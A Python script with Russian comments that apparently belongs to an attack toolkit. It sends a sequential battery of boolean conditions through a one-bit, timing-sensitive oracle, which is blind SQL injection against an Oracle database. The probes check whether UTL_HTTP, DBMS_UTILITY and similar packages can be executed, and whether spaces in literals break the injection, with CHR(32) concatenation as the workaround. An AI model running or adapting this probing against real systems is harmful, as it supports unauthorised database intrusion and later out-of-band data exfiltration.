"""Разделение двух гипотез: пробел в литерале или недоступный EXECUTE (F-14).

`UTL_HTTP.URLENCODE('a b')` вернула ложь, а `UTL_RAW`/`DBMS_UTILITY` из того
же слота отработали. Отличить «EXECUTE недоступен» от «ломается пробел»
можно только сравнением: литерал без пробела и та же функция с другим
аргументом.

Пробы идут строго последовательно: канал — один бит, и параллельные запросы
к одному эндпоинту дают нестабильные тайминги.

Запуск: python3 tools/grp/space_exec_battery.py
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import person_all as pa          # noqa: E402
from jdbc_src import LIMIT, log  # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
OUT = os.path.join(ROOT, 'data', 'grp', 'space_exec.json')

PROBES = [
    ('пробел в литерале: длина',
     "LENGTH('a b')=3"),
    ('пробел в литерале: длина без него',
     "LENGTH('ab')=2"),
    ('UTL_HTTP.URLENCODE без пробела',
     "UTL_HTTP.URLENCODE('ab') IS NOT NULL"),
    ('UTL_HTTP.URLENCODE с пробелом',
     "UTL_HTTP.URLENCODE('a b') IS NOT NULL"),
    ('DBMS_RANDOM.VALUE (контроль вызова функции)',
     "DBMS_RANDOM.VALUE IS NOT NULL"),
    ('DBMS_UTILITY.GET_HASH_VALUE (контроль вызова с аргументами)',
     "DBMS_UTILITY.GET_HASH_VALUE('a',1,1) IS NOT NULL"),
    ('UTL_HTTP.URLENCODE, аргумент собран через CHR(32)',
     "UTL_HTTP.URLENCODE('a'||CHR(32)||'b') IS NOT NULL"),
    ('UTL_HTTP.BODY_HEX_TO_STRING (вторая функция пакета)',
     "UTL_HTTP.BODY_HEX_TO_STRING('41') IS NOT NULL"),
]


def probe(cond):
    size = len(cond.encode('utf-8'))
    if size > LIMIT:
        log('  условие не помещается (%d б): %s' % (size, cond[:60]))
        return None
    try:
        return bool(pa.oracle(cond, mode='or'))
    except Exception as exc:  # noqa: BLE001 — сеть отвечает по-разному
        log('  ошибка: %s' % str(exc)[:60])
        return None


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('Пробы строго последовательные: канал отдаёт один бит, '
                 'параллельные запросы дают нестабильные тайминги.'),
        'probes': [],
    }

    def save():
        with open(OUT, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    for title, cond in PROBES:
        value = probe(cond)
        state['probes'].append({'probe': title, 'result': value})
        log('%-52s %s' % (title, {True: 'да', False: 'нет', None: '?'}[value]))
        save()
    log('записано: %s' % OUT)


if __name__ == '__main__':
    main()
